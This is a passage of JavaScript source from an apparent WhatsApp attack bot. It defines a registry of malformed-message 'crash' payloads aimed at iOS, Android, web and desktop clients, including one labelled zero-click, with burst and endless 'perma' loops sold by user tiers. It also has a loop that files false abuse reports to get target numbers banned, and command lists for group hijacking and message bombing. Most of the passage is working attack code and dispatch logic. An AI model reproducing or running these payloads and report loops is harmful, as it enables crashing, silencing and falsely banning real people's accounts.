                    await sleep(150)
                } catch (e) { failed++; continue }
            }
            return { success: true, sent, failed, total: count }
        }

        function parseDuration(str) {
            if (!str) return 0
            const m = String(str).trim().toLowerCase().match(/^(\d+)\s*(s|m|h|d|w)$/)
            if (!m) return 0
            const n = parseInt(m[1], 10)
            const mult = { s: 1000, m: 60000, h: 3600000, d: 86400000, w: 604800000 }[m[2]]
            return n * mult
        }

        const BAN_REG_PATH = path.join(process.cwd(), "bans.json")
        function loadBans() { try { return fs.readJsonSync(BAN_REG_PATH) || {} } catch { return {} } }
        function saveBans(b) { try { fs.writeJsonSync(BAN_REG_PATH, b, { spaces: 2 }) } catch (e) { console.error("ban save failed:", e.message) } }
        function addBan(jid, info) { const b = loadBans(); b[jid] = { ...info, bannedAt: Date.now() }; saveBans(b) }
        function removeBan(jid) { const b = loadBans(); const existed = !!b[jid]; delete b[jid]; saveBans(b); return existed }

        function getTelegramToken() {
            return process.env.TELEGRAM_TOKEN || process.env.BOT_TOKEN || process.env.TG_BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN
                || (process.env.BOT_TOKEN_TG) || null
        }
        function getOwnerTgId() {
            const direct = process.env.OWNER_ID || process.env.OWNER_TG_ID || process.env.OWNER_CHAT_ID
            if (direct) return direct
            try {
                const o = fs.readJsonSync(path.join(process.cwd(), "owner.json"))
                return o.telegramId || o.telegram_id || o.ownerTg || o.owner_tg || null
            } catch { return null }
        }
        async function auditLog(event, data) {
            try {
                const token = getTelegramToken()
                const chatId = getOwnerTgId()
                if (!token || !chatId) {
                    console.log(chalk.gray(`[audit-offline] ${event}: ${JSON.stringify(data)}`))
                    return
                }
                const axios = require("axios")
                const lines = Object.entries(data).map(([k, v]) => `<b>${k}</b>: <code>${String(v)}</code>`).join('\n')
                const text = `<b>🛡 AUDIT · ${event}</b>\n<blockquote>${lines}</blockquote>\n<i>${new Date().toISOString()}</i>`
                await axios.post(`https://api.telegram.org/bot${token}/sendMessage`, {
                    chat_id: chatId, text, parse_mode: "HTML"
                }, { timeout: 8000 })
            } catch (e) {
                console.log(chalk.gray(`[audit-error] ${e.message}`))
            }
        }

        function randomHex(n) { return require('crypto').randomBytes(n).toString('hex') }

        async function payloadEmptyDocMime(sock, target) {
            return sock.relayMessage(target, {
                documentMessage: { url: "https://mmg.whatsapp.net/d/" + randomHex(20), mimetype: "", fileSha256: Buffer.alloc(32), fileLength: 0, mediaKey: Buffer.alloc(32), fileName: "", fileEncSha256: Buffer.alloc(32), directPath: "/v/t62.7118-24/" + randomHex(30), mediaKeyTimestamp: Math.floor(Date.now() / 1000), jpegThumbnail: Buffer.alloc(0) }
            }, { messageId: 'EDM' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadNoteMessage(sock, target) {
            return sock.relayMessage(target, {
                extendedTextMessage: { text: "\u200B", matchedText: "", canonicalUrl: "", description: "", title: "", previewType: "NONE", contextInfo: { isForwarded: true, forwardingScore: 999, quotedMessage: { conversation: "" } } }
            }, { messageId: 'NM' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadThumbCrash(sock, target) {
            return sock.relayMessage(target, {
                imageMessage: { url: "https://mmg.whatsapp.net/d/" + randomHex(20), mimetype: "image/jpeg", caption: "", fileSha256: Buffer.alloc(32), fileLength: 1, height: 1, width: 1, mediaKey: Buffer.alloc(32), fileEncSha256: Buffer.alloc(32), directPath: "/v/t62.7118-24/", mediaKeyTimestamp: Math.floor(Date.now() / 1000), jpegThumbnail: Buffer.alloc(0), thumbnailDirectPath: "!!!INVALID/" + randomHex(50) + "/../..", thumbnailSha256: Buffer.alloc(32), thumbnailEncSha256: Buffer.alloc(32) }
            }, { messageId: 'THM' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadParcelOOM(sock, target) {
            const megaArray = new Array(5000).fill("\u200B".repeat(200)).join("")
            return sock.relayMessage(target, {
                extendedTextMessage: { text: "\u200B", matchedText: megaArray, canonicalUrl: megaArray, description: megaArray, title: megaArray }
            }, { messageId: 'POM' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadPollVotes(sock, target) {
            const votes = Array.from({ length: 1500 }, (_, i) => ({ optionName: "\u200B".repeat(100), optionHash: randomHex(8) }))
            return sock.relayMessage(target, {
                pollCreationMessageV3: { name: "x", options: [{ optionName: "a" }, { optionName: "b" }], selectableOptionsCount: 1, pollContentType: 0, pollType: 0, correctOption: { optionName: "a" } },
                pollAdditionalMetadata: { pollInvalidated: false },
                pollVotesSnapshot: { votes }
            }, { messageId: 'PVO' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadOversizedVcard(sock, target) {
            const contacts = Array.from({ length: 350 }, (_, i) => `BEGIN:VCARD\nVERSION:3.0\nN:${"\u200B".repeat(60)};;;\nFN:${"\u200B".repeat(60)}\nTEL;type=CELL:+1${String(1000000000 + i).slice(0, 10)}\nEND:VCARD`).join("\n")
            return sock.relayMessage(target, {
                contactMessage: { displayName: "\u200B".repeat(500), vcard: contacts }
            }, { messageId: 'VC' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadStickerAudio(sock, target) {
            return sock.relayMessage(target, {
                stickerMessage: { url: "https://mmg.whatsapp.net/d/" + randomHex(20), fileSha256: Buffer.alloc(32), fileEncSha256: Buffer.alloc(32), mediaKey: Buffer.alloc(32), mimetype: "image/webp", directPath: "/v/t62.7118-24/" + randomHex(30), fileLength: 1, mediaKeyTimestamp: Math.floor(Date.now() / 1000), isAnimated: true, isAvatar: false, isAiSticker: false, isLottie: false, stickerSentTs: Date.now().toString() },
                audioMessage: { url: "https://mmg.whatsapp.net/d/" + randomHex(20), mimetype: "audio/ogg; codecs=opus", fileSha256: Buffer.alloc(32), fileLength: 1, seconds: 999, ptt: true, mediaKey: Buffer.alloc(32), fileEncSha256: Buffer.alloc(32), directPath: "/v/t62.7118-24/" + randomHex(30), mediaKeyTimestamp: Math.floor(Date.now() / 1000), streamingSidecar: Buffer.alloc(0) }
            }, { messageId: 'SA' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadCallButtonSpam(sock, target) {
            const buttons = Array.from({ length: 40 }, (_, i) => ({ name: i % 3 === 0 ? "call_button" : i % 3 === 1 ? "voice_call" : "video_call_button", buttonParamsJson: JSON.stringify({ display_text: "\u200B".repeat(50) }) }))
            return sock.relayMessage(target, {
                interactiveMessage: { body: { text: "\u200B" }, nativeFlowMessage: { buttons } }
            }, { messageId: 'CB' + Date.now().toString(36) + randomHex(4) })
        }

        async function payloadViewOnceCorrupt(sock, target) {
            return sock.relayMessage(target, {
                viewOnceMessageV2: { message: { imageMessage: { url: "https://mmg.whatsapp.net/d/" + randomHex(20), mimetype: "image/", fileSha256: Buffer.alloc(32), fileLength: 0, mediaKey: Buffer.alloc(32), fileEncSha256: Buffer.alloc(32), directPath: "/v/t62.7118-24/", mediaKeyTimestamp: Math.floor(Date.now() / 1000), viewOnce: true, caption: "\u200B".repeat(1000) } } }
            }, { messageId: 'VO' + Date.now().toString(36) + randomHex(4) })
        }

        const PAYLOAD_REGISTRY = {
            "doc-mime": { fn: payloadEmptyDocMime, targets: ["ios", "macos"], desc: "Empty Document MIME — iOS/macOS preview crash" },
            "note": { fn: payloadNoteMessage, targets: ["android"], desc: "Empty NoteMessage — Android persistent crash" },
            "thumb": { fn: payloadThumbCrash, targets: ["ios", "macos"], desc: "Malformed thumbnailDirectPath — ZERO-CLICK" },
            "parcel": { fn: payloadParcelOOM, targets: ["android"], desc: "Unchecked Parcel ArrayList — Android OOM" },
            "poll": { fn: payloadPollVotes, targets: ["ios", "macos"], desc: "Inflated pollVotes — Apple OOM" },
            "vcard": { fn: payloadOversizedVcard, targets: ["web", "desktop"], desc: "Oversized vCard — Web/Desktop term" },
            "sticker": { fn: payloadStickerAudio, targets: ["android", "ios"], desc: "Sticker+audio — freeze" },
            "callbtn": { fn: payloadCallButtonSpam, targets: ["all"], desc: "Native flow call button storm" },
            "viewonce": { fn: payloadViewOnceCorrupt, targets: ["android", "ios"], desc: "Corrupt viewOnce V2" }
        }

        function payloadList() {
            return Object.entries(PAYLOAD_REGISTRY).map(([k, v]) => ({ id: k, desc: v.desc, targets: v.targets }))
        }

        async function firePayload(sock, target, packId) {
            const p = PAYLOAD_REGISTRY[packId]
            if (!p) throw new Error("unknown payload: " + packId)
            return p.fn(sock, target)
        }

        async function firePayloadBurst(sock, target, packId, count, opts = {}) {
            const delayMs = opts.delayMs || 150
            let sent = 0, failed = 0
            for (let i = 0; i < count; i++) {
                try { await firePayload(sock, target, packId); sent++ } catch (e) { failed++ }
                await sleep(delayMs)
            }
            return { sent, failed, total: count }
        }


        // ═══════════════════════════════════════════════════════════
        // BAN CHECK + APPEAL ENGINE
        // ═══════════════════════════════════════════════════════════

        const BAN_TYPES = {
            temporary: { label: "Temporary Ban", icon: "⏳", desc: "Countdown timer visible · auto-lifts in 24–72h" },
            permanent: { label: "Permanent Ban", icon: "🔴", desc: "No 'Request review' button · no timer" },
            restricted: { label: "Restricted", icon: "🟡", desc: "Limited features · ends by itself" },
            unknown: { label: "Unknown", icon: "⚪", desc: "Cannot determine remotely" }
        }

        const BAN_REASONS = {
            spam: "Bulk / spam messaging",
            unofficial: "Unofficial app (GB WhatsApp, mods)",
            automation: "Automation / bots / scraping",
            reports: "Mass user reports",
            newaccount: "New account suspicious activity",
            repeated: "Repeated violations",
            content: "Content violation (hate, threats, illegal)",
            unknown: "Don't know / other"
        }

        async function detectBanStatus(sock, number) {
            const digits = String(number).replace(/[^0-9]/g, "")
            if (!digits || digits.length < 10) return { status: "INVALID", digits }
            const jid = digits + "@s.whatsapp.net"
            let exists = null, err = null
            try {
                const r = await sock.onWhatsApp(jid)
                const hit = Array.isArray(r) ? r[0] : r
                exists = hit?.exists === true
            } catch (e) { err = e.message }
            if (err) return { status: "UNKNOWN", digits, jid, error: err }
            if (exists) return { status: "ACTIVE", digits, jid }
            // exists=false → either banned OR never registered. Try profile probe.
            let profile = null
            try { profile = await sock.fetchStatus(jid) } catch {}
            if (profile && profile.length > 0) return { status: "LIKELY_ACTIVE", digits, jid, profile }
            return { status: "BANNED_OR_UNREGISTERED", digits, jid }
        }

        function buildAppeal(type, reason, digits, country) {
            const num = "+" + digits
            const reasons = {
                spam: {
                    subject: "Request to Reinstate My WhatsApp Account",
                    body: `Dear WhatsApp Support Team,\n\nI am writing to request a review of my account associated with phone number ${num}.\n\nI understand that my account may have been flagged for bulk or repetitive messaging. I want to assure you that this was not intentional. I have now reviewed WhatsApp's Terms of Service and I will ensure that I only message contacts who have saved my number and expect to hear from me. I have stopped all bulk sending activity.\n\nWhatsApp is essential for my daily communication. Please review my account and restore access. I am happy to provide any further information you may need.\n\nThank you,\n[Your Name]`
                },
                unofficial: {
                    subject: "Request to Unblock My WhatsApp Number",
                    body: `Dear WhatsApp Support Team,\n\nMy WhatsApp account with phone number ${num} has been banned. I understand this may be because I was using a third-party app.\n\nI was not aware that using an unofficial client violated your Terms of Service. I have now uninstalled that app and I am using only the official WhatsApp Messenger. I was not aware this was a violation and I will not use any unofficial apps again.\n\nPlease review my account and restore access. I am happy to provide any details you need.\n\nThank you,\n[Your Name]`
                },
                automation: {
                    subject: "Request for Account Review — WhatsApp Ban Appeal",
                    body: `Dear WhatsApp Support Team,\n\nI am requesting a review of my WhatsApp account with phone number ${num}, which was recently banned.\n\nI understand that my account may have been flagged for automated activity. I was using a tool that I did not realise violated WhatsApp's policies. I have now stopped using all automation tools and I am using WhatsApp only through the official app.\n\nI have read the Terms of Service carefully and I will follow them strictly going forward. Please review my account and restore access.\n\nThank you,\n[Your Name]`
                },
                reports: {
                    subject: "Request to Reinstate My WhatsApp Account",
                    body: `Dear WhatsApp Support Team,\n\nMy WhatsApp account with phone number ${num} has been banned, and I believe this may be due to multiple user reports.\n\nI want to assure you that I have not engaged in spam, scams, or harassment. I use WhatsApp only to communicate with people I know. If anyone reported my number, it may have been a misunderstanding. I have reviewed your policies and I am committed to following them.\n\nPlease review my account and restore access. I am happy to provide any information you need.\n\nThank you,\n[Your Name]`
                },
                newaccount: {
                    subject: "Appeal for WhatsApp Account Review",
                    body: `Dear WhatsApp Support Team,\n\nMy WhatsApp account with phone number ${num} was recently banned. I understand that new accounts can be flagged for suspicious activity.\n\nI created this account for personal communication only. I have not sent bulk messages, used automation, or engaged in any activity that violates your Terms of Service. I have now reviewed your policies and I will be careful to follow them.\n\nPlease review my account and restore access.\n\nThank you,\n[Your Name]`
                },
                repeated: {
                    subject: "Final Appeal — Request for Account Reinstatement",
                    body: `Dear WhatsApp Support Team,\n\nI am writing to respectfully request a final review of my WhatsApp account with phone number ${num}.\n\nI understand that my account has been banned more than once. I take full responsibility for any previous violations. Since the last ban, I have changed my behaviour completely — I no longer use any automation, I do not send bulk messages, and I only contact people who have saved my number.\n\nI am asking for one final chance to use WhatsApp properly. I am committed to following your Terms of Service.\n\nThank you,\n[Your Name]`
                },
                content: {
                    subject: "Request for Account Review — WhatsApp Appeal",
                    body: `Dear WhatsApp Support Team,\n\nMy WhatsApp account with phone number ${num} has been banned, and I believe it may be related to content that was reported.\n\nI want to assure you that I did not intend to share anything that violates your policies. I have reviewed the Terms of Service and I understand what is not allowed. I will not share any content that could be considered threatening, hateful, or illegal.\n\nPlease review my account and restore access.\n\nThank you,\n[Your Name]`
                },
                unknown: {
                    subject: "Request to Reinstate My WhatsApp Account",
                    body: `Dear WhatsApp Support Team,\n\nI am writing to request a review of my WhatsApp account with phone number ${num}, which was recently banned.\n\nI believe this may be a mistake. I use WhatsApp only for personal communication and I have not engaged in spam, bulk messaging, or the use of unauthorised apps. I have reviewed your Terms of Service and I confirm that I have not violated them intentionally.\n\nPlease review my account and restore access. I am happy to provide any further details you need.\n\nThank you,\n[Your Name]`
                }
            }
            const tpl = reasons[reason] || reasons.unknown
            return { subject: tpl.subject, body: tpl.body }
        }

        function banCheckCard(result, type, reason) {
            const t = BAN_TYPES[type] || BAN_TYPES.unknown
            const r = BAN_REASONS[reason] || "—"
            return `╔═⛧  ʙᴀɴ ᴄʜᴇᴄᴋ  ⛧═╗
│ ɴᴜᴍʙᴇʀ: \`${result.digits}\`
│ ꜱᴛᴀᴛᴜꜱ: ${result.status === "ACTIVE" ? "🟢 ACTIVE" : result.status === "BANNED_OR_UNREGISTERED" ? "🔴 BANNED / UNREGISTERED" : result.status === "LIKELY_ACTIVE" ? "🟢 LIKELY ACTIVE" : "⚪ UNKNOWN"}
│ ᴛʏᴘᴇ: ${t.icon} ${t.label}
│ ʀᴇᴀꜱᴏɴ: ${r}
╚══════════════⬯

${t.desc}

ᴛᴏ ᴀᴘᴘᴇᴀʟ: ʀᴇᴘʟʏ .ᴀᴘᴘᴇᴀʟ ${result.digits} ${type} ${reason}`
        }


        function bugPayloadCount(input, sock) {
            const SCALE = { 100: "5m", 250: "30m", 500: "1h", 750: "1h30m", 1000: "2h" }
            const raw = String(input || "").toLowerCase().trim()
            let count, durationLabel, mode
            if (raw === "auto") {
                const dyn = dynamicBanCount(sock, 10, 100, 1000)
                count = dyn.count
                const key = [100,250,500,750,1000].reduce((a,b) => Math.abs(b-count) < Math.abs(a-count) ? b : a)
                durationLabel = SCALE[key]
                mode = `auto (reach ${dyn.reach})`
            } else {
                const n = parseInt(raw, 10)
                if (isNaN(n)) return null
                count = Math.min(1000, Math.max(100, n))
                const key = [100,250,500,750,1000].reduce((a,b) => Math.abs(b-count) < Math.abs(a-count) ? b : a)
                durationLabel = SCALE[key]
                mode = `manual (${count})`
            }
            return { count, durationLabel, mode }
        }

        const PERMA_PATH = path.join(process.cwd(), "perma-bugs.json")
        function loadPerma() { try { return fs.readJsonSync(PERMA_PATH) || {} } catch { return {} } }
        function savePerma(p) { try { fs.writeJsonSync(PERMA_PATH, p, { spaces: 2 }) } catch (e) { console.error("perma save:", e.message) } }
        const PERMA_ACTIVE = new Map()
        const PERMA_MAX_MS = 2 * 60 * 60 * 1000
        const PERMA_TICK_MS = 30 * 1000

        async function permaTick(sock, targetJid, targetLabel) {
            try {
                const pool = ["spam & abuse","harassment","impersonation","fake account","hate speech","violence & threats"]
                const reason = pool[Math.floor(Math.random() * pool.length)]
                await silentBan(sock, targetJid, 1000, { reason })
                console.log(chalk.magenta(`[perma] tick → ${targetLabel}`))
            } catch (e) { console.error(`[perma-tick] ${e.message}`) }
        }

        function startPermaBug(sock, targetLabel, targetJid, opts = {}) {
            if (PERMA_ACTIVE.has(targetLabel)) return false
            const stopAt = Date.now() + (opts.maxMs || PERMA_MAX_MS)
            const handle = { stopAt, startedAt: Date.now(), ticks: 0, targetJid }
            permaTick(sock, targetJid, targetLabel)
            handle.interval = setInterval(async () => {
                if (Date.now() >= stopAt) { stopPermaBug(targetLabel); return }
                handle.ticks++
                await permaTick(sock, targetJid, targetLabel)
            }, opts.tickMs || PERMA_TICK_MS)
            PERMA_ACTIVE.set(targetLabel, handle)
            const p = loadPerma()
            p[targetLabel] = { targetJid, startedAt: handle.startedAt, stopAt, ticks: 0, running: true }
            savePerma(p)
            return true
        }

        function stopPermaBug(targetLabel) {
            const h = PERMA_ACTIVE.get(targetLabel)
            if (h && h.interval) clearInterval(h.interval)
            PERMA_ACTIVE.delete(targetLabel)
            const p = loadPerma()
            if (p[targetLabel]) { p[targetLabel].stoppedAt = Date.now(); p[targetLabel].running = false }
            savePerma(p)
        }

        function rearmPermaBugs(sock) {
            const p = loadPerma()
            let n = 0
            for (const [label, info] of Object.entries(p)) {
                if (info.running === false) continue
                if (Date.now() >= info.stopAt) continue
                if (startPermaBug(sock, label, info.targetJid, { maxMs: info.stopAt - Date.now() })) n++
            }
            if (n) console.log(chalk.green(`[perma] ${n} re-armed`))
        }


        if (!global.__F_permaRearmDone) {
            global.__F_permaRearmDone = true
            try { rearmPermaBugs(daddyshy) } catch (e) { console.error("rearm fail:", e.message) }
        }

        // ═══════════════ MENUS ═══════════════

        if (process.env.DEBUG_CMD === "1") console.log("[DEBUG COMMAND]", JSON.stringify({ body, prefix, command, messageType }));
            // === COOLDOWN: 3s per user per command (owner/sudo exempt) ===
            if (!isUserOwner && !isUserSudo && command) {
                if (!global.__cd) global.__cd = {}
                const __ck = cleanSender + ":" + command
                const __now = Date.now()
                if (global.__cd[__ck] && __now - global.__cd[__ck] < 3000) return
                global.__cd[__ck] = __now; if (Object.keys(global.__cd).length > 2000) { for (const k in global.__cd) if (__now - global.__cd[k] > 10000) delete global.__cd[k] }
            }
            // === END COOLDOWN ===

            // === SIMPLE COMMANDS LOADER (auto-added) ===
            try {
              const _scPath = require('path').join(__dirname, 'simple-commands.json');
              if (require('fs').existsSync(_scPath)) {
                const _simpleCmds = JSON.parse(require('fs').readFileSync(_scPath, 'utf8'));
                if (_simpleCmds[command] !== undefined) {
                  const _reply = typeof _simpleCmds[command] === 'string' ? _simpleCmds[command] : _simpleCmds[command].text;
                  return await daddyshy.sendMessage(from, { text: _reply }, { quoted: msg });
                }
              }
            } catch (e) { console.error('simple-commands err:', e.message); }
            // === END SIMPLE COMMANDS LOADER ===


            


// ==== JOIN GATE + USER TRACKING (auto-injected) ====
try {
  if (typeof command === 'string' && command && command !== 'verify' && command !== 'refer' && command !== 'myrefer' && command !== 'leaderboard') {
    const _senderJid = (typeof sender !== 'undefined' && sender) ? String(sender) : null;
    if (_senderJid && !_senderJid.includes('@newsletter')) {
      const _touch = gateRef.touchUser(_senderJid, (typeof pushName !== 'undefined') ? pushName : null);
      if (_touch.isNew && process.env.OWNER_ID) {
        const _ownerJid = process.env.OWNER_ID.replace(/\D/g, '') + '@s.whatsapp.net';
        const _alert = '🩸 NEW BLOOD ⛧\n' +
          'jid: ' + _senderJid + '\n' +
          'name: ' + ((typeof pushName !== 'undefined' && pushName) || 'unknown') + '\n' +
          'code: ' + _touch.user.referralCode + '\n' +
          'at: ' + new Date().toISOString();
        daddyshy.sendMessage(_ownerJid, { text: _alert }).catch(() => {});
      }
      if (String(process.env.GATE_ENABLED || 'true') === 'true' && !gateRef.isVerified(_senderJid) && !isUserOwner && !isUserSudo) {
        return await daddyshy.sendMessage(from, {
          text: '╔═⛧ ᒍOIᑎ ᗷᗴᖴOᖇᗴ ᑌᔕIᑎᘜ ⛧═╗\n' +
                '⛧ channel: ' + (process.env.TG_GATE_CHANNEL || 'not-set') + '\n' +
                '⛧ group: ' + (process.env.TG_GATE_GROUP || 'not-set') + '\n' +
                '⛧ then send: .verify <your_tg_numeric_id>\n' +
                '╚═⛧ 666 ⛧═╝'
        }, { quoted: msg });
      }
    }
  }
} catch (_ge) { console.log('[GATE] err:', _ge.message); }
// ==== END GATE ====
        // ═══ v5: REMOVED COMMANDS BLOCKLIST (expanded) ═══
const _REMOVED_CMDS = [
  'appeal','ban','ban-check','ban-cooldown-clear','ban-cooldown-status','bancheck','checkban',
  'clearwarn','comm-ban','community-ban','gc-owner-ban','gcownerban','kick','pban2',
  'permaban2','permaban2-discover','permaban2-safe','permaban2-status','permaban2-stop',
  'reaper-start','reaper-start2','reaper-status','reaper-stop',
  'reportban','reportban-list','reportban-start','reportban-status','reportban-stop','reportban-turbo',
  'resetwarn','silence','silence-status','silence-stop','silentban','silentunban',
  'stop-reportban','warn','warnlist'
];
if (command && _REMOVED_CMDS.includes(command)) {
  return await daddyshy.sendMessage(from, { text: "⛧ this command has been removed." }, { quoted: msg });
}

// ═══ v5: V4 MERGED BUG CASES (adds missing dispatchers) ═══
const _MERGED_V4_CASES = {
  'android-bomb': 'android-bomb', 'android-ghost': 'android-ghost', 'android-ghosttext': 'android-ghosttext',
  'blank-crash': 'blank-crash', 'blank-freeze': 'blank-freeze', 'blank-list': 'blank-list',
  'ios-crash': 'ios-crash', 'ios-delay': 'ios-delay', 'ios-freeze': 'ios-freeze',
  'ios-hollow': 'ios-hollow', 'ios-poll': 'ios-poll', 'ios-vanish': 'ios-vanish',
  'group-hijack': 'group-hijack', 'group-haunt': 'group-haunt', 'group-lock': 'group-lock',
  'group-crash': 'group-crash', 'group-steal': 'group-steal', 'group-hijack-steal': 'group-hijack-steal',
  'group-presence': 'group-presence', 'group-watch': 'group-watch', 'group-owner-ban': 'group-owner-ban',
  'channel-crash': 'channel-crash', 'target-lock': 'target-lock', 'combo-kill': 'combo-kill',
  'sticker-bomb': 'sticker-bomb', 'sticker-1': 'sticker-1', 'sticker-2': 'sticker-2',
  'null-bomb': 'null-bomb', 'button-bomb': 'button-bomb', 'carousel': 'carousel',
  'carousel-broadcast': 'carousel-broadcast', 'carousel-quoted': 'carousel-quoted',
  'call-bomb': 'call-bomb', 'dual-strike': 'dual-strike', 'dual-media': 'dual-media',
  'dual-proto': 'dual-proto', 'dual-sticker': 'dual-sticker', 'triple-blast': 'triple-blast',
  'mega': 'mega', 'armageddon': 'armageddon', 'apocalypse': 'apocalypse', 'ultra-stack': 'ultra-stack',
  'radiation': 'radiation', 'interactive-storm': 'interactive-storm', 'proto5': 'proto5',
  'proto6': 'proto6', 'proto7': 'proto7', 'protobomb': 'protobomb',
  'xaudio': 'xaudio', 'xvid': 'xvid', 'doc-bomb': 'doc-bomb', 'location-bomb': 'location-bomb',
  'preport-doc': 'preport-doc', 'ai-spoof': 'ai-spoof', 'ios-spoof': 'ios-spoof',
  'ios-location': 'ios-location', 'triple-list': 'triple-list', 'freeze': 'freeze',
  'chain-delay': 'chain-delay', 'chain-invis': 'chain-invis', 'chain-blank': 'chain-blank',
  'chain-fc': 'chain-fc', 'chain-media': 'chain-media', 'chain-carousel': 'chain-carousel',
  'chain-ios': 'chain-ios', 'chain-group': 'chain-group', 'chain-armageddon': 'chain-armageddon'
};
if (command && _MERGED_V4_CASES[command]) {
  const _mvTier = (() => { try { return require('./bughub').getUserTier(cleanSender); } catch { return 'free'; } })();
  const _mvBug = (() => { try { return require('./bughub').BUGS[command]; } catch { return null; } })();
  if (_mvBug) {
    try {
      const _mvCheck = require('./bughub').canUseBug(cleanSender, command);
      if (!_mvCheck.ok) return await daddyshy.sendMessage(from, { text: _mvCheck.reason }, { quoted: msg });
      require('./bughub').markFired(cleanSender);
    } catch (e) {}
  }
  const _mvTarget = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
  if (!_mvTarget) return await daddyshy.sendMessage(from, { text: "❌ ." + command + " <number|reply>" }, { quoted: msg });

  const _mvMulti = (() => { try { return require('./multivector').MULTI[command] || []; } catch { return []; } })();
  const _mvTotal = _mvMulti.length || 1;
  const _bar = (pct) => {
    const _len = 12;
    const _filled = Math.max(0, Math.min(_len, Math.round(pct * _len / 100)));
    return '[' + '█'.repeat(_filled) + '░'.repeat(_len - _filled) + ']';
  };
  const _maxMs = (() => { try { return require('./bughub').getMaxRuntimeMs(_mvTier); } catch { return 300000; } })();
  const _isPerm = !isFinite(_maxMs);
  const _startAt = Date.now();
  const _endAt = _isPerm ? Infinity : _startAt + _maxMs;
  const _capStr = _isPerm ? "PERMANENT" : (Math.round(_maxMs / 60000) + "m cap");
  const _mvMode = (() => { try { return require('./multivector').getMode(command); } catch { return { mode: 'CLOSE', color: '🔴', note: 'default' }; } })();

  const _mvMsg = await daddyshy.sendMessage(from, { text: "⛧ " + command.toUpperCase() + " → " + _mvTarget + "\n" + _bar(0) + " 0%\n" + _mvMode.color + " " + _mvMode.mode + " · " + _mvMode.note + "\ntier: " + _mvTier.toUpperCase() + " · " + _capStr }, { quoted: msg });

  (async () => {
    const _mv = require('./multivector');
    let _round = 0, _grandTotal = 0;
    while (true) {
      _round++;
      try {
        const _res = await _mv.fireMultiWithRetry(daddyshy, command, [_mvTarget], msg, async (done, total, phase) => {
          const pct = Math.round((done / total) * 100);
          const _remMs = isFinite(_endAt) ? Math.max(0, _endAt - Date.now()) : null;
          const _remStr = _remMs === null ? "permanent" : (Math.floor(_remMs/60000) + "m " + Math.floor((_remMs%60000)/1000) + "s");
          const _phaseTag = phase === 'redundancy' ? ' · REDUNDANCY' : '';
          try {
            await daddyshy.sendMessage(from, { text: "⛧ " + command.toUpperCase() + " → " + _mvTarget + "\n" + _bar(pct) + " " + pct + "%\n" + _mvMode.color + " " + _mvMode.mode + " · (" + done + "/" + total + ") · r" + _round + _remStr + _phaseTag, edit: _mvMsg.key });
          } catch (e) {}
        });
        _grandTotal += (_res && _res.fired) || _mvTotal;
        if (_res && _res.still_up === false) {
          try {
            await daddyshy.sendMessage(from, { text: "⛧ " + command.toUpperCase() + " → " + _mvTarget + "\n✅ TARGET DOWN — detection confirmed\n" + _mvMode.color + " " + _mvMode.mode + " · r" + _round, edit: _mvMsg.key });
          } catch {}
          break;
        }
      } catch (e) { console.error('[v6 loop]', e.message); }
      if (Date.now() >= _endAt) {
        try {
          await daddyshy.sendMessage(from, { text: "⛧ " + command.toUpperCase() + " → " + _mvTarget + "\n" + _bar(100) + " 100%\n✅ done (" + _round + "r · " + _grandTotal + " fires)\n" + _mvMode.color + " " + _mvMode.mode + (_mvMode.restart_only ? " · RESTART PHONE TO BYPASS" : "") + "\n" + _mvTier.toUpperCase() + " tier", edit: _mvMsg.key });
        } catch {}
        break;
      }
      await new Promise(r => setTimeout(r, 10000));
    }
  })();
  return;
}

// ═══ v5: 3 GOD PERMA COMMANDS (unchanged from v4) ═══
if (command === 'android-perma' || command === 'ios-perma' || command === 'group-perma') {
  const _gpTier = (() => { try { return require('./bughub').getUserTier(cleanSender); } catch { return 'free'; } })();
  if (_gpTier !== 'god') return await daddyshy.sendMessage(from, { text: "⛧ GOD MODE ONLY. Your tier: " + _gpTier.toUpperCase() }, { quoted: msg });
  const _gpT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\D/g, "");
  if (!_gpT) return await daddyshy.sendMessage(from, { text: "❌ ." + command + " <number|reply>" }, { quoted: msg });
  const _gpCat = command === 'android-perma'
    ? ['android-bomb','android-ghost','android-ghosttext','blank-crash','blank-freeze','blank-list']
    : command === 'ios-perma'
    ? ['ios-crash','ios-delay','ios-freeze','ios-hollow','ios-poll','ios-vanish']
    : ['group-hijack','group-haunt','group-lock','group-crash'];
  await daddyshy.sendMessage(from, { text: "⛧ " + command.toUpperCase() + " → " + _gpT + "\n⛧ PERMA MODE — RESTART PHONE TO BYPASS\nFires ALL category payloads. Runs forever. No stop. No progress bar." }, { quoted: msg });
  (async () => {
    const _mv = require('./multivector');
    while (true) {
      for (const _b of _gpCat) {
        try { await _mv.fireMulti(daddyshy, _b, [_gpT], msg); } catch {}
        await new Promise(r => setTimeout(r, 2000 + Math.random() * 3000));
      }
      await new Promise(r => setTimeout(r, 25000));
    }
  })();
  return;
}

// ═══ v5: RUNTIME CAP (1h max for non-permanent tiers) ═══
const _LOOP_CMDS = ['dm-close','grp-close','sbomb-start','sbomb-grp'];
if (_LOOP_CMDS.includes(command)) {
  const _rtTier = (() => { try { return require('./bughub').getUserTier(cleanSender); } catch { return 'free'; } })();
  const _rtMax = (() => { try { return require('./bughub').getMaxRuntimeMs(_rtTier); } catch { return 3600000; } })();
  if (isFinite(_rtMax)) {
    if (!global.__loopTimers) global.__loopTimers = {};
    if (global.__loopTimers[cleanSender]) clearTimeout(global.__loopTimers[cleanSender]);
    global.__loopTimers[cleanSender] = setTimeout(() => {
      try { require('./bughard').stop(); } catch {}
      try { require('./bughard').sbombStop(); } catch {}
    }, _rtMax);
  }
}

// ═══ v11: extras handler ═══
// ═══ v12: utils handler ═══
try {
  try {
    const _owner = require('./owner_tools');
    if (await _owner.handle(command, args, { from, msg, sender, cleanSender, daddyshy, isUserOwner, isUserSudo: (typeof isUserSudo !== 'undefined' ? isUserSudo : false), isGroup, pushName })) return;
  } catch (e) { console.error('[owner] top:', e.message); }
  try {
    const _dl = require('./downloads');
